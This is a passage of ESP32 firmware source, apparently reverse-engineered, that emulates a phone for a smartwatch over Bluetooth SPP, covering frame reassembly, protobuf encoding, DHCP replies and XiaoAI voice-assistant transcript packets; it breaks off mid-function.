  struct pbuf* packet = pbuf_alloc(PBUF_LINK, static_cast<u16_t>(length), PBUF_POOL);
  if (!packet || pbuf_take(packet, bytes, length) != ERR_OK) {
    if (packet) pbuf_free(packet);
    ++gWatchNetworkDroppedPackets;
    return false;
  }
  const err_t result = tcpip_input(packet, gWatchNetworkNetif);
  if (result != ERR_OK) {
    pbuf_free(packet);
    ++gWatchNetworkDroppedPackets;
    Serial.printf("WATCH_NETWORK_RX_INJECT_FAILED result=%d len=%u\n", static_cast<int>(result), static_cast<unsigned>(length));
    return false;
  }
  ++gWatchNetworkRxPackets;
  // Return-path tracer: log the uplink with protocol / src / dst.
  {
    const size_t ihl = static_cast<size_t>(bytes[0] & 0x0f) * 4;
    const uint8_t proto = bytes[9];
    const char* protoName = (proto == 6) ? "tcp" : (proto == 17) ? "udp" : (proto == 1) ? "icmp" : "ip";
    Serial.printf("WATCH_UPLINK_TO_LWIP proto=%u(%s) src=%d.%d.%d.%d dst=%d.%d.%d.%d",
                  static_cast<unsigned>(proto), protoName,
                  bytes[12], bytes[13], bytes[14], bytes[15],
                  bytes[16], bytes[17], bytes[18], bytes[19]);
    if ((proto == 6 || proto == 17) && length >= ihl + 4) {
      const uint16_t sport = (static_cast<uint16_t>(bytes[ihl]) << 8) | bytes[ihl + 1];
      const uint16_t dport = (static_cast<uint16_t>(bytes[ihl + 2]) << 8) | bytes[ihl + 3];
      Serial.printf(" sport=%u dport=%u", static_cast<unsigned>(sport), static_cast<unsigned>(dport));
    }
    Serial.printf(" len=%u\n", static_cast<unsigned>(length));
  }
  return true;
}

void drainWatchNetworkTx(uint8_t& sequence) {
  if (!gWatchNetworkTxQueue || !watchBt.connected()) return;
  if (!gWatchNetworkTxDrainScratch) return;
  if (!ensureScratchBuffers()) return;
  while (xQueueReceive(gWatchNetworkTxQueue, gWatchNetworkTxDrainScratch, 0) == pdTRUE) {
    const uint8_t txSeq = sequence;
    const uint8_t* b = gWatchNetworkTxDrainScratch->bytes;
    const size_t n = gWatchNetworkTxDrainScratch->length;
    Serial.printf("WATCH_RETURN_DRAIN len=%u q_left=%u\n",
                  static_cast<unsigned>(n),
                  static_cast<unsigned>(uxQueueMessagesWaiting(gWatchNetworkTxQueue)));
    gRawCommandPayloadScratch[0] = 7;
    gRawCommandPayloadScratch[1] = 1;
    memcpy(gRawCommandPayloadScratch + 2, b, n);
    if (!writeSppV2Frame(3, sequence++, gRawCommandPayloadScratch, n + 2)) {
      ++gWatchNetworkDroppedPackets;
      Serial.printf("WATCH_RETURN_DROP stage=spp_write seq=%u len=%u total_drop=%lu\n",
                    static_cast<unsigned>(txSeq), static_cast<unsigned>(n),
                    static_cast<unsigned long>(gWatchNetworkDroppedPackets));
      break;
    }
    Serial.printf("WATCH_RETURN_SPP_SENT seq=%u len=%u\n",
                  static_cast<unsigned>(txSeq), static_cast<unsigned>(n));
  }
}

void resetSppRxAssembler() {
  gSppRxBuffered = 0;
}

void dropSppRxPrefix(size_t count) {
  if (count == 0 || gSppRxBuffered == 0) return;
  if (count >= gSppRxBuffered) {
    gSppRxBuffered = 0;
    return;
  }
  memmove(gSppRxFrame, gSppRxFrame + count, gSppRxBuffered - count);
  gSppRxBuffered -= count;
}

void logSppRxParserState(const char* stage) {
  Serial.printf("SPP_RX_PARSER stage=%s buffered=%u queue=%d resync_bytes=%lu crc_fail=%lu oversize=%lu partial_timeouts=%lu dropped=%lu\n",
                stage ? stage : "unknown",
                static_cast<unsigned>(gSppRxBuffered),
                watchRxAvailable(),
                static_cast<unsigned long>(gSppRxResyncBytes),
                static_cast<unsigned long>(gSppRxCrcFailures),
                static_cast<unsigned long>(gSppRxOversizeHeaders),
                static_cast<unsigned long>(gSppRxPartialTimeouts),
                static_cast<unsigned long>(watchRxDroppedBytes));
}

bool readSppV2Frame(SppV2Frame& output, uint32_t timeoutMs) {
  uint8_t* buffer = gSppRxFrame;
  const uint32_t startedAt = millis();
  while (millis() - startedAt < timeoutMs) {
    // Resynchronise one byte at a time, but keep all incomplete data across
    // readSppV2Frame() calls. The old implementation used a local buffered=0
    // and silently discarded a partial frame whenever a wait timed out.
    while (gSppRxBuffered >= 2 && (buffer[0] != 0xa5 || buffer[1] != 0xa5)) {
      dropSppRxPrefix(1);
      ++gSppRxResyncBytes;
    }

    if (gSppRxBuffered >= 8) {
      const size_t payloadLength = static_cast<size_t>(buffer[4] | (static_cast<uint16_t>(buffer[5]) << 8));
      if (payloadLength > kSppV2PayloadMax) {
        dropSppRxPrefix(1);
        ++gSppRxOversizeHeaders;
        continue;
      }
      const size_t frameLength = payloadLength + 8;
      if (gSppRxBuffered >= frameLength) {
        const uint16_t expected = static_cast<uint16_t>(buffer[6] | (static_cast<uint16_t>(buffer[7]) << 8));
        if (crc16Arc(buffer + 8, payloadLength) != expected) {
          dropSppRxPrefix(1);
          ++gSppRxCrcFailures;
          continue;
        }
        output.type = buffer[2] & 0x0f;
        output.sequence = buffer[3];
        output.payloadLength = payloadLength;
        if (payloadLength > 0) memcpy(output.payload, buffer + 8, payloadLength);
        dropSppRxPrefix(frameLength);
        return true;
      }
    }

    // Pull every byte already delivered by BluetoothSerial into the persistent
    // assembler, but never overflow the frame buffer. Extra frames remain in
    // the FreeRTOS queue and are consumed by the next call.
    bool received = false;
    while (gSppRxBuffered < 8 + kSppV2PayloadMax) {
      const int next = readWatchByte();
      if (next < 0) break;
      buffer[gSppRxBuffered++] = static_cast<uint8_t>(next);
      received = true;
      if (gSppRxBuffered >= 8) {
        const size_t payloadLength = static_cast<size_t>(buffer[4] | (static_cast<uint16_t>(buffer[5]) << 8));
        if (buffer[0] == 0xa5 && buffer[1] == 0xa5 && payloadLength <= kSppV2PayloadMax && gSppRxBuffered >= payloadLength + 8) break;
      }
    }
    if (!received) delay(2);
  }
  if (gSppRxBuffered > 0) ++gSppRxPartialTimeouts;
  return false;
}

// The SPP Hello has a small plaintext response that is not an SPPv2 frame.
// Drain it with strict bounds before the SPPv2 assembler starts consuming data.
bool startSppV2Session(const char* label) {
  if (watchBt.write(kSppHello, sizeof(kSppHello)) != sizeof(kSppHello)) {
    Serial.printf("%s_SPP_HELLO_WRITE_FAILED\n", label);
    return false;
  }

  const uint32_t startedAt = millis();
  size_t drainedBytes = 0;
  while (millis() - startedAt < kSppHelloDrainWindowMs && drainedBytes < kSppHelloDrainMaxBytes) {
    while (watchRxAvailable() > 0 && drainedBytes < kSppHelloDrainMaxBytes) {
      if (readWatchByte() < 0) break;
      ++drainedBytes;
    }
    delay(1);
  }
  resetSppRxAssembler();
  Serial.printf("%s_SPP_HELLO_SENT drained=%u\n", label, static_cast<unsigned>(drainedBytes));

  if (watchBt.write(kSppV2SessionStartRequest, sizeof(kSppV2SessionStartRequest)) != sizeof(kSppV2SessionStartRequest)) {
    Serial.printf("%s_SESSION_WRITE_FAILED\n", label);
    return false;
  }
  return true;
}

bool hmacSha256(const uint8_t* key, size_t keyLength, const uint8_t* message, size_t messageLength, uint8_t output[32]) {
  const mbedtls_md_info_t* info = mbedtls_md_info_from_type(MBEDTLS_MD_SHA256);
  return info && mbedtls_md_hmac(info, key, keyLength, message, messageLength, output) == 0;
}

bool readProtoVarint(const uint8_t* data, size_t length, size_t& cursor, uint32_t& value) {
  value = 0;
  for (uint8_t shift = 0; shift < 32 && cursor < length; shift += 7) {
    const uint8_t next = data[cursor++];
    value |= static_cast<uint32_t>(next & 0x7f) << shift;
    if (!(next & 0x80)) return true;
  }
  return false;
}

bool protoVarintField(const uint8_t* data, size_t length, uint32_t wantedField, uint32_t& value) {
  size_t cursor = 0;
  while (cursor < length) {
    uint32_t tag = 0;
    if (!readProtoVarint(data, length, cursor, tag)) return false;
    const uint32_t field = tag >> 3, wire = tag & 7;
    if (wire == 0) {
      uint32_t next = 0;
      if (!readProtoVarint(data, length, cursor, next)) return false;
      if (field == wantedField) { value = next; return true; }
    } else if (wire == 2) {
      uint32_t size = 0;
      if (!readProtoVarint(data, length, cursor, size) || size > length - cursor) return false;
      cursor += size;
    } else if (wire == 5) {
      if (length - cursor < 4) return false;
      cursor += 4;
    } else if (wire == 1) {
      if (length - cursor < 8) return false;
      cursor += 8;
    } else return false;
  }
  return false;
}

bool protoBytesField(const uint8_t* data, size_t length, uint32_t wantedField, const uint8_t*& value, size_t& valueLength) {
  size_t cursor = 0;
  while (cursor < length) {
    uint32_t tag = 0;
    if (!readProtoVarint(data, length, cursor, tag)) return false;
    const uint32_t field = tag >> 3, wire = tag & 7;
    if (wire == 2) {
      uint32_t size = 0;
      if (!readProtoVarint(data, length, cursor, size) || size > length - cursor) return false;
      if (field == wantedField) { value = data + cursor; valueLength = size; return true; }
      cursor += size;
    } else if (wire == 0) {
      uint32_t ignored = 0;
      if (!readProtoVarint(data, length, cursor, ignored)) return false;
    } else if (wire == 5) {
      if (length - cursor < 4) return false;
      cursor += 4;
    } else if (wire == 1) {
      if (length - cursor < 8) return false;
      cursor += 8;
    } else return false;
  }
  return false;
}

bool skipProtoField(const uint8_t* data, size_t length, size_t& cursor, uint32_t wire) {
  uint32_t size = 0;
  if (wire == 0) return readProtoVarint(data, length, cursor, size);
  if (wire == 2) {
    return readProtoVarint(data, length, cursor, size) && size <= length - cursor && ((cursor += size), true);
  }
  if (wire == 5 && length - cursor >= 4) { cursor += 4; return true; }
  if (wire == 1 && length - cursor >= 8) { cursor += 8; return true; }
  return false;
}

class ProtoWriter {
 public:
  ProtoWriter(uint8_t* output, size_t capacity) : output_(output), capacity_(capacity) {}
  bool putByte(uint8_t value) { if (length_ >= capacity_) return false; output_[length_++] = value; return true; }
  bool putVarint(uint32_t value) {
    do { if (!putByte(static_cast<uint8_t>((value & 0x7f) | (value > 0x7f ? 0x80 : 0)))) return false; value >>= 7; } while (value);
    return true;
  }
  bool putBytesField(uint32_t field, const uint8_t* value, size_t valueLength) {
    return valueLength <= UINT32_MAX && putVarint((field << 3) | 2) && putVarint(static_cast<uint32_t>(valueLength)) && putRaw(value, valueLength);
  }
  bool putStringField(uint32_t field, const char* value) { return putBytesField(field, reinterpret_cast<const uint8_t*>(value), strlen(value)); }
  bool putRaw(const uint8_t* value, size_t valueLength) {
    if (valueLength > capacity_ - length_) return false;
    if (valueLength) memcpy(output_ + length_, value, valueLength);
    length_ += valueLength;
    return true;
  }
  size_t length() const { return length_; }
 private:
  uint8_t* output_;
  size_t capacity_;
  size_t length_ = 0;
};

bool protoNthBytesField(const uint8_t* data, size_t length, uint32_t wantedField,
                        uint32_t wantedIndex, const uint8_t*& value, size_t& valueLength) {
  size_t cursor = 0;
  uint32_t seen = 0;
  while (cursor < length) {
    uint32_t tag = 0;
    if (!readProtoVarint(data, length, cursor, tag)) return false;
    const uint32_t field = tag >> 3, wire = tag & 7;
    if (wire == 2) {
      uint32_t size = 0;
      if (!readProtoVarint(data, length, cursor, size) || size > length - cursor) return false;
      if (field == wantedField) {
        if (seen == wantedIndex) {
          value = data + cursor;
          valueLength = size;
          return true;
        }
        ++seen;
      }
      cursor += size;
    } else if (wire == 0) {
      uint32_t ignored = 0;
      if (!readProtoVarint(data, length, cursor, ignored)) return false;
    } else if (wire == 5) {
      if (length - cursor < 4) return false;
      cursor += 4;
    } else if (wire == 1) {
      if (length - cursor < 8) return false;
      cursor += 8;
    } else {
      return false;
    }
  }
  return false;
}

bool protoStringEquals(const uint8_t* data, size_t length, uint32_t field, const char* expected) {
  const uint8_t* value = nullptr;
  size_t valueLength = 0;
  if (!expected || !protoBytesField(data, length, field, value, valueLength)) return false;
  const size_t expectedLength = strlen(expected);
  return valueLength == expectedLength && memcmp(value, expected, expectedLength) == 0;
}

// Round-4 type2/id109:
// outer field4 -> field71 -> repeated field1 rule records.
// Extract the live watch_manual rule version/update timestamp (record field5).
bool parseRound4Id109State(const uint8_t* pb, size_t pbLength,
                           uint32_t& watchManualTimestamp,
                           uint32_t& watchSnapTimestamp) {
  watchManualTimestamp = 0;
  watchSnapTimestamp = 0;

  uint32_t type = 0, id = 0;
  if (!protoVarintField(pb, pbLength, 1, type) ||
      !protoVarintField(pb, pbLength, 2, id) ||
      type != 2 || id != 109) return false;

  const uint8_t* outer4 = nullptr;
  size_t outer4Length = 0;
  if (!protoBytesField(pb, pbLength, 4, outer4, outer4Length)) return false;

  const uint8_t* rules = nullptr;
  size_t rulesLength = 0;
  if (!protoBytesField(outer4, outer4Length, 71, rules, rulesLength)) return false;

  bool foundManual = false;
  for (uint32_t index = 0; index < 8; ++index) {
    const uint8_t* record = nullptr;
    size_t recordLength = 0;
    if (!protoNthBytesField(rules, rulesLength, 1, index, record, recordLength)) break;

    uint32_t timestamp = 0;
    protoVarintField(record, recordLength, 5, timestamp);
    if (protoStringEquals(record, recordLength, 2, "watch_manual")) {
      watchManualTimestamp = timestamp;
      foundManual = true;
    } else if (protoStringEquals(record, recordLength, 2, "watch_snap_rule")) {
      watchSnapTimestamp = timestamp;
    }
  }
  return foundManual;
}

// Build the exact Round-4 type2/id110 schema, but source field5 from the
// CURRENT watch's id109 response rather than hardcoding the captured timestamp.
bool buildRound4Id110(uint32_t liveTimestamp,
                      uint8_t* output, size_t capacity, size_t& outputLength) {
  uint8_t record[40]{};
  ProtoWriter recordWriter(record, sizeof(record));
  if (!recordWriter.putVarint((1u << 3) | 0u) || !recordWriter.putVarint(1) ||
      !recordWriter.putStringField(2, "manual_zen_rule") ||
      !recordWriter.putVarint((3u << 3) | 0u) || !recordWriter.putVarint(0) ||
      !recordWriter.putVarint((4u << 3) | 0u) || !recordWriter.putVarint(0) ||
      !recordWriter.putVarint((5u << 3) | 0u) || !recordWriter.putVarint(liveTimestamp)) {
    return false;
  }

  uint8_t repeatedRules[48]{};
  ProtoWriter rulesWriter(repeatedRules, sizeof(repeatedRules));
  if (!rulesWriter.putBytesField(1, record, recordWriter.length())) return false;

  uint8_t system[56]{};
  ProtoWriter systemWriter(system, sizeof(system));
  if (!systemWriter.putBytesField(71, repeatedRules, rulesWriter.length())) return false;

  ProtoWriter packetWriter(output, capacity);
  if (!packetWriter.putVarint((1u << 3) | 0u) || !packetWriter.putVarint(2) ||
      !packetWriter.putVarint((2u << 3) | 0u) || !packetWriter.putVarint(110) ||
      !packetWriter.putBytesField(4, system, systemWriter.length())) return false;

  outputLength = packetWriter.length();
  return true;
}

bool buildSyncNetworkStatus(uint8_t* output, size_t capacity, size_t& outputLength) {
  uint8_t networkStatus[4]{};
  ProtoWriter statusWriter(networkStatus, sizeof(networkStatus));
  if (!statusWriter.putVarint((1u << 3) | 0u) || !statusWriter.putVarint(2)) return false;

  uint8_t system[12]{};
  ProtoWriter systemWriter(system, sizeof(system));
  if (!systemWriter.putBytesField(59, networkStatus, statusWriter.length())) return false;

  ProtoWriter packetWriter(output, capacity);
  if (!packetWriter.putVarint((1u << 3) | 0u) || !packetWriter.putVarint(2) ||
      !packetWriter.putVarint((2u << 3) | 0u) || !packetWriter.putVarint(92) ||
      !packetWriter.putBytesField(4, system, systemWriter.length())) return false;
  outputLength = packetWriter.length();
  return true;
}

// --- vNext: native XiaoAI transcript and channel-7 DHCP emulation ---
bool buildXiaoAiTranscript(const char* text, bool finalResult, uint32_t eventCode,
                           uint8_t* output, size_t capacity, size_t& outputLength) {
  if (!text) text = "";
  const size_t textLength = strlen(text);
  if (textLength > 700) return false;

  uint8_t textNode[720]{};
  ProtoWriter textWriter(textNode, sizeof(textNode));
  if (!textWriter.putBytesField(1, reinterpret_cast<const uint8_t*>(text), textLength)) return false;

  uint8_t level1[736]{};
  ProtoWriter level1Writer(level1, sizeof(level1));
  if (!level1Writer.putBytesField(1, textNode, textWriter.length())) return false;

  uint8_t payload[752]{};
  ProtoWriter payloadWriter(payload, sizeof(payload));
  if (!payloadWriter.putVarint((1u << 3) | 0u) || !payloadWriter.putVarint(finalResult ? 1u : 0u) ||
      !payloadWriter.putBytesField(2, level1, level1Writer.length())) return false;

  uint8_t assistantInner[800]{};
  ProtoWriter assistantWriter(assistantInner, sizeof(assistantInner));
  if (!assistantWriter.putVarint((3u << 3) | 0u) || !assistantWriter.putVarint(eventCode) ||
      !assistantWriter.putBytesField(13, payload, payloadWriter.length()) ||
      !assistantWriter.putVarint((2u << 3) | 0u) || !assistantWriter.putVarint(0)) return false;

  uint8_t assistantMid[816]{};
  ProtoWriter midWriter(assistantMid, sizeof(assistantMid));
  if (!midWriter.putBytesField(2, assistantInner, assistantWriter.length())) return false;

  uint8_t assistantOuter[832]{};
  ProtoWriter outerWriter(assistantOuter, sizeof(assistantOuter));
  if (!outerWriter.putBytesField(1, assistantMid, midWriter.length())) return false;

  ProtoWriter commandWriter(output, capacity);
  if (!commandWriter.putVarint((1u << 3) | 0u) || !commandWriter.putVarint(14) ||
      !commandWriter.putVarint((2u << 3) | 0u) || !commandWriter.putVarint(0) ||
      !commandWriter.putBytesField(16, assistantOuter, outerWriter.length())) return false;
  outputLength = commandWriter.length();
  return true;
}

// Confirmed against the official round-3 phone trace.  The 15-byte native
// XiaoAI lifecycle packet is:
//   08 0e 10 00 82 01 08 0a 06 12 04 18 <state> 10 00
// state=0 is sent immediately before the final transcript; state=7 closes the
// native assistant transaction after the phone has delivered its result.
bool buildXiaoAiState(uint32_t state, uint8_t* output, size_t capacity, size_t& outputLength) {
  uint8_t inner[8]{};
  ProtoWriter innerWriter(inner, sizeof(inner));
  if (!innerWriter.putVarint((3u << 3) | 0u) || !innerWriter.putVarint(state) ||
      !innerWriter.putVarint((2u << 3) | 0u) || !innerWriter.putVarint(0)) return false;

  uint8_t mid[12]{};
  ProtoWriter midWriter(mid, sizeof(mid));
  if (!midWriter.putBytesField(2, inner, innerWriter.length())) return false;

  uint8_t outer[16]{};
  ProtoWriter outerWriter(outer, sizeof(outer));
  if (!outerWriter.putBytesField(1, mid, midWriter.length())) return false;

  ProtoWriter commandWriter(output, capacity);
  if (!commandWriter.putVarint((1u << 3) | 0u) || !commandWriter.putVarint(14) ||
      !commandWriter.putVarint((2u << 3) | 0u) || !commandWriter.putVarint(0) ||
      !commandWriter.putBytesField(16, outer, outerWriter.length())) return false;
  outputLength = commandWriter.length();
  return true;
}

uint16_t ipv4HeaderChecksum(const uint8_t* bytes, size_t length) {
  uint32_t sum = 0;
  for (size_t i = 0; i + 1 < length; i += 2) sum += (static_cast<uint16_t>(bytes[i]) << 8) | bytes[i + 1];
  if (length & 1) sum += static_cast<uint16_t>(bytes[length - 1]) << 8;
  while (sum >> 16) sum = (sum & 0xffffu) + (sum >> 16);
  return static_cast<uint16_t>(~sum);
}

bool sendWatchNetworkRaw(uint8_t& sequence, const uint8_t* bytes, size_t length) {
  if (!bytes || length == 0 || length > kWatchNetworkPacketMax || length + 2 > kSppV2PayloadMax) return false;
  if (!ensureScratchBuffers()) return false;
  gRawCommandPayloadScratch[0] = 7;
  gRawCommandPayloadScratch[1] = 1;
  memcpy(gRawCommandPayloadScratch + 2, bytes, length);
  return writeSppV2Frame(3, sequence++, gRawCommandPayloadScratch, length + 2);
}

uint8_t dhcpMessageType(const uint8_t* bootp, size_t length) {
  if (!bootp || length < 240 || bootp[236] != 0x63 || bootp[237] != 0x82 || bootp[238] != 0x53 || bootp[239] != 0x63) return 0;
  size_t cursor = 240;
  while (cursor < length) {
    const uint8_t code = bootp[cursor++];
    if (code == 255) break;
    if (code == 0) continue;
    if (cursor >= length) break;
    const uint8_t optionLength = bootp[cursor++];
    if (optionLength > length - cursor) break;
    if (code == 53 && optionLength == 1) return bootp[cursor];
    cursor += optionLength;
  }
  return 0;
}

bool sendWatchDhcpReply(uint8_t& sequence, const uint8_t* requestBootp, size_t requestLength, uint8_t replyType) {
  if (!requestBootp || requestLength < 240 || (replyType != 2 && replyType != 5)) return false;
  uint8_t packet[340]{};
  constexpr size_t ipLen = 20, udpLen = 8, bootpFixed = 240;
  uint8_t* ip = packet;
  uint8_t* udp = packet + ipLen;
  uint8_t* bootp = udp + udpLen;

  bootp[0] = 2; // BOOTREPLY
  bootp[1] = requestBootp[1];
  bootp[2] = requestBootp[2];
  bootp[3] = 0;
  memcpy(bootp + 4, requestBootp + 4, 4); // xid
  bootp[10] = 0; bootp[11] = 0; // flags = 0 (official phone behaviour)
  bootp[16] = 10; bootp[17] = 1; bootp[18] = 10; bootp[19] = 2; // yiaddr
  bootp[20] = 10; bootp[21] = 1; bootp[22] = 10; bootp[23] = 1; // siaddr
  memcpy(bootp + 28, requestBootp + 28, 16); // chaddr
  bootp[236] = 0x63; bootp[237] = 0x82; bootp[238] = 0x53; bootp[239] = 0x63;
  size_t o = bootpFixed;
  auto put = [&](uint8_t code, const uint8_t* value, uint8_t n) {
    bootp[o++] = code; bootp[o++] = n; memcpy(bootp + o, value, n); o += n;
  };
  const uint8_t typeValue[] = {replyType}; put(53, typeValue, 1);
  const uint8_t mask[] = {255,255,255,0}; put(1, mask, 4);
  const uint8_t router[] = {10,1,10,1}; put(3, router, 4);
  const uint8_t lease[] = {0x10,0x0e,0x00,0x00}; put(51, lease, 4); // 3600 s LE
  const uint8_t serverId[] = {10,1,10,1}; put(54, serverId, 4);
  const uint8_t dns[] = {114,114,114,114}; put(6, dns, 4);
  bootp[o++] = 255;
  const size_t bootpLength = o;
  const size_t udpLength = udpLen + bootpLength;
  const size_t totalLength = ipLen + udpLength;

  ip[0] = 0x45; ip[1] = 0;
  ip[2] = static_cast<uint8_t>(totalLength >> 8); ip[3] = static_cast<uint8_t>(totalLength & 0xff);
  ip[4] = 0; ip[5] = static_cast<uint8_t>(esp_random() & 0xff);
  ip[6] = 0; ip[7] = 0; ip[8] = 64; ip[9] = 17;
  ip[12] = 10; ip[13] = 1; ip[14] = 10; ip[15] = 1;
  ip[16] = 255; ip[17] = 255; ip[18] = 255; ip[19] = 255;
  const uint16_t checksum = ipv4HeaderChecksum(ip, ipLen);
  ip[10] = static_cast<uint8_t>(checksum >> 8); ip[11] = static_cast<uint8_t>(checksum & 0xff);

  udp[0] = 0; udp[1] = 67; udp[2] = 0; udp[3] = 68;
  udp[4] = static_cast<uint8_t>(udpLength >> 8); udp[5] = static_cast<uint8_t>(udpLength & 0xff);
  udp[6] = 0; udp[7] = 0; // IPv4 UDP checksum may be zero.
  const bool sent = sendWatchNetworkRaw(sequence, packet, totalLength);
  if (sent) Serial.println(replyType == 2 ? "WATCH_DHCP_OFFER ip=10.1.10.2 gateway=10.1.10.1 dns=114.114.114.114" :
                                            "WATCH_DHCP_ACK ip=10.1.10.2 gateway=10.1.10.1 dns=114.114.114.114");
  return sent;
}

bool handleWatchDhcp(const uint8_t* bytes, size_t length, uint8_t& sequence) {
  if (!bytes || length < 20 || (bytes[0] >> 4) != 4) return false;
  const size_t ihl = static_cast<size_t>(bytes[0] & 0x0f) * 4;
  if (ihl < 20 || length < ihl + 8 || bytes[9] != 17) return false;
  const uint8_t* udp = bytes + ihl;
  const uint16_t srcPort = (static_cast<uint16_t>(udp[0]) << 8) | udp[1];
  const uint16_t dstPort = (static_cast<uint16_t>(udp[2]) << 8) | udp[3];
  const uint16_t udpLength = (static_cast<uint16_t>(udp[4]) << 8) | udp[5];
  if (srcPort != 68 || dstPort != 67 || udpLength < 8 + 240 || ihl + udpLength > length) return false;
  const uint8_t* bootp = udp + 8;
  const size_t bootpLength = udpLength - 8;
  const uint8_t type = dhcpMessageType(bootp, bootpLength);
  if (type == 1) { sendWatchDhcpReply(sequence, bootp, bootpLength, 2); Serial.println("WATCH_DHCP_DISCOVER"); return true; }
  if (type == 3) { sendWatchDhcpReply(sequence, bootp, bootpLength, 5); Serial.println("WATCH_DHCP_REQUEST"); return true; }
  return false;
}

bool sendPendingXiaoAiStart(uint8_t& sequence, const uint8_t encKey[16]) {
  if (!gXiaoAiStartPending || !nativeXiaoAiReturn) return true;
  gXiaoAiStartPending = false;
  uint8_t pb[128]{}; size_t pbLength = 0;
  if (!buildXiaoAiTranscript("", false, 1, pb, sizeof(pb), pbLength)) return false;
  const bool ok = sendEncryptedWatchPb(sequence, encKey, pb, pbLength);
  Serial.printf("XIAOAI_TRANSCRIPT_START_SENT ok=%s event=1 bytes=%u confirmed_shape=true\n", ok ? "true" : "false", static_cast<unsigned>(pbLength));
  if (ok) markXiaoAiProgress("start_empty_partial");
  return ok;
}

void scheduleXiaoAiEnd(uint32_t delayMs = kXiaoAiEndDelayMs) {
  gXiaoAiEndPending = true;
  gXiaoAiEndDueMs = millis() + delayMs;
}

bool sendPendingXiaoAiEnd(uint8_t& sequence, const uint8_t encKey[16]) {
  if (!gXiaoAiEndPending || !nativeXiaoAiReturn) return true;
  if (static_cast<int32_t>(millis() - gXiaoAiEndDueMs) < 0) return true;
  gXiaoAiEndPending = false;
  uint8_t pb[32]{}; size_t pbLength = 0;
  if (!buildXiaoAiState(7, pb, sizeof(pb), pbLength)) return false;
  const bool ok = sendEncryptedWatchPb(sequence, encKey, pb, pbLength);
  Serial.printf("XIAOAI_STATE_END_SENT ok=%s state=7 bytes=%u confirmed_shape=true\n",
                ok ? "true" : "false", static_cast<unsigned>(pbLength));
  if (ok) finishXiaoAiSession("state7_sent");
  return ok;
}

bool scheduleRollingAsrIfDue() {
  if (!gXiaoAiSessionActive || !gWatchStreamCaptureActive || gWatchStreamCaptureFileFailed ||
      !gWatchStreamCaptureFsReady || gWatchAsrTask || gXiaoAiFinalAsrPending ||
      gXiaoAiAudioMs < gXiaoAiNextPartialAudioMs) return false;
  // Close/reopen around the snapshot so the partial reader never races a
  // simultaneously-open SPIFFS writer handle on cores/framework versions that
  // do not guarantee coherent concurrent access to one file.
  char partialPacketPath[48]{};
  char partialWavPath[48]{};
  buildSessionAsrPaths(gXiaoAiActiveSessionId, false, partialPacketPath, sizeof(partialPacketPath),
                       partialWavPath, sizeof(partialWavPath));
  if (gWatchStreamCaptureFile) {
    gWatchStreamCaptureFile.flush();
    gWatchStreamCaptureFile.close();
  }
  const bool copied = copySpiffsFile(kWatchStreamCapturePath, partialPacketPath);
  gWatchStreamCaptureFile = SPIFFS.open(kWatchStreamCapturePath, FILE_APPEND);
  if (!gWatchStreamCaptureFile) {
    gWatchStreamCaptureFileFailed = true;
    Serial.println("WATCH_ASR_PARTIAL_REOPEN_FAILED");
    SPIFFS.remove(partialPacketPath);
    return false;
  }
  if (!copied) {
    Serial.println("WATCH_ASR_PARTIAL_SNAPSHOT_FAILED");
    return false;
  }
  if (!scheduleWatchAsrJob(partialPacketPath, partialWavPath, false, gXiaoAiActiveSessionId)) {
    SPIFFS.remove(partialPacketPath);
    return false;
  }
  gXiaoAiNextPartialAudioMs = gXiaoAiAudioMs + kXiaoAiRollingIntervalMs;
  Serial.printf("WATCH_ASR_PARTIAL_SCHEDULED session=%lu audio_ms=%lu next_audio_ms=%lu\n",
                static_cast<unsigned long>(gXiaoAiActiveSessionId),
                static_cast<unsigned long>(gXiaoAiAudioMs),
                static_cast<unsigned long>(gXiaoAiNextPartialAudioMs));
  return true;
}

void scheduleDeferredFinalAsrIfReady() {
  if (!gXiaoAiFinalAsrPending || gWatchAsrTask) return;
  const uint32_t sessionId = gXiaoAiFinalPendingSessionId;
  if (sessionId == 0 || sessionId != gXiaoAiActiveSessionId) {
    gXiaoAiFinalAsrPending = false;
    if (gXiaoAiFinalPacketPath[0]) SPIFFS.remove(gXiaoAiFinalPacketPath);
    if (gXiaoAiFinalWavPath[0]) SPIFFS.remove(gXiaoAiFinalWavPath);
    return;
  }
  if (scheduleWatchAsrJob(gXiaoAiFinalPacketPath, gXiaoAiFinalWavPath, true, sessionId)) {
    gXiaoAiFinalAsrPending = false;
    Serial.printf("WATCH_ASR_FINAL_RESUMED session=%lu\n", static_cast<unsigned long>(sessionId));
  }
}

void serviceXiaoAiAssistantCompletion() {
  if (!gXiaoAiSessionActive || !gXiaoAiAwaitAssistant) return;
  if (gXiaoAiAssistantDoneSessionId == gXiaoAiActiveSessionId) {
    gXiaoAiAwaitAssistant = false;
    scheduleXiaoAiEnd();
    Serial.printf("XIAOAI_ASSISTANT_COMPLETE session=%lu native_answer_return=false end_scheduled=true\n",
                  static_cast<unsigned long>(gXiaoAiActiveSessionId));
  }
}

void serviceXiaoAiNoProgressTimeout() {
  // Never close an Assistant transaction only because cloud progress is slow
  // while the user is still speaking. The deadline is evaluated after ch3 END.
  if (!gXiaoAiSessionActive || gWatchStreamCaptureActive || gXiaoAiEndPending || gXiaoAiLastProgressMs == 0) return;
  const uint32_t age = millis() - gXiaoAiLastProgressMs;
  if (age < kXiaoAiNoProgressTimeoutMs) return;
  Serial.printf("XIAOAI_NO_PROGRESS_TIMEOUT session=%lu age_ms=%lu threshold_ms=%lu inferred_guard=true\n",
                static_cast<unsigned long>(gXiaoAiActiveSessionId),
                static_cast<unsigned long>(age),
                static_cast<unsigned long>(kXiaoAiNoProgressTimeoutMs));
  scheduleXiaoAiEnd(0);
}

void drainAsrResultToWatch(uint8_t& sequence, const uint8_t encKey[16]) {
  if (!gAsrResultQueue) return;
  AsrResultMessage result;
  while (xQueueReceive(gAsrResultQueue, &result, 0) == pdTRUE) {
    if (!gXiaoAiSessionActive || result.sessionId == 0 || result.sessionId != gXiaoAiActiveSessionId) {
      Serial.printf("XIAOAI_ASR_RESULT_STALE result_session=%lu active_session=%lu final=%s\n",
                    static_cast<unsigned long>(result.sessionId),
                    static_cast<unsigned long>(gXiaoAiActiveSessionId),
                    result.finalResult ? "true" : "false");
      continue;
    }
    if (!result.ok || !nativeXiaoAiReturn) {
      if (result.finalResult) scheduleXiaoAiEnd(0);
      continue;
    }

    if (!result.finalResult) {
      if (gXiaoAiFinalSent || strcmp(result.text, gXiaoAiLastPartial) == 0) continue;
      uint8_t partialPb[1024]{}; size_t partialLength = 0;
      if (buildXiaoAiTranscript(result.text, false, 1, partialPb, sizeof(partialPb), partialLength) &&
